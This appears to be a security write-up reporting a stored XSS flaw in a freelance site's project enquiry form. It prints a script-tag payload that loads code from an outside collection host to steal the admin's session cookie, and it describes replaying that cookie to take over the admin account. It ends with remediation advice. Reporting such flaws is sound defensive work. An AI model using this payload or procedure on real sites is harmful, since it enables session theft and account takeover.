## Title
Stored XSS in Freelance Project Enquiry Form Leads to Admin Session Hijacking and Account Takeover

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
A Stored Cross-Site Scripting (`XSS`) vulnerability exists in the Start a Project enquiry form at `https://freelance.pwnedbox.site/`. User input submitted to the `Name` and `Message` fields is stored and rendered in the admin panel without context-aware output encoding. An unauthenticated attacker can submit an external script payload that fires when an administrator views the enquiry, capturing the admin's `PHPSESSID` and allowing full admin account takeover.

## Vulnerable Endpoint
`https://freelance.pwnedbox.site/`

## Payload Used
```
  '"><script src=https://xss.report/c/cybrnoob></script>
```
## POC / Steps to Reproduce
1. Interact with the interface at `https://freelance.pwnedbox.site/` and submit the payloads at the `Start a Project` form as seen below.
    <img width="960" height="540" alt="SCR-20261130-poed" src="https://github.com/user-attachments/assets/b6cae264-fcbd-4818-8db2-658c2ce8539f" />

2. Login to the admin panel to view the submitted enquiry and see if the payload is reflected in the source code.
  - Here it can be seen that it reflects in two input boxes - `Name` and `Message`.
    <img width="960" height="540" alt="SCR-20261130-poqh" src="https://github.com/user-attachments/assets/0b3851a6-7296-4d92-877c-5a3bcacd3cca" />
    <img width="960" height="540" alt="SCR-20261130-pord" src="https://github.com/user-attachments/assets/4e2edfc4-b92a-440b-a92e-4845b30f0227" />
    <img width="960" height="540" alt="SCR-20261130-pstv" src="https://github.com/user-attachments/assets/02e018ab-e09e-4c2a-a5a9-ecf0b39cc7bb" />

3. The payload includes a callback to the attacker controlled domain wherein the captured session content will be displayed.
    <img width="960" height="540" alt="SCR-20261130-ppdi" src="https://github.com/user-attachments/assets/25dbd12a-757c-422a-b84c-059811a23bfe" />
    
4. Using the `PHPSESSID` captured at the attacker controlled domain, try to login to the admin panel.
  - Here we open an incognito window and successfully login to the admin account using the captured cookie.
    <img width="960" height="540" alt="SCR-20261130-pqfu" src="https://github.com/user-attachments/assets/4a8388da-fe48-4f46-87ad-5ad552b3b53c" />
    <img width="960" height="540" alt="SCR-20261130-pqky" src="https://github.com/user-attachments/assets/ac704720-01b0-4650-a720-8f868614b7a0" />

5. With the captured admin session, the attacker has full administrative access to the application, including viewing, modifying, or exfiltrating all stored enquiries and any other data available to the admin role.

## Impact / Risk
1. An attacker can steal session cookies and impersonate any user who views the stored content.
2. Malicious script can display fake login forms, steal credentials, or perform administrative actions in the CMS origin.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat all parameters as untrusted.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. For inline scripts, use JSON encoding plus HTML-safe escaping of <, >, &, ', and ".
5. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
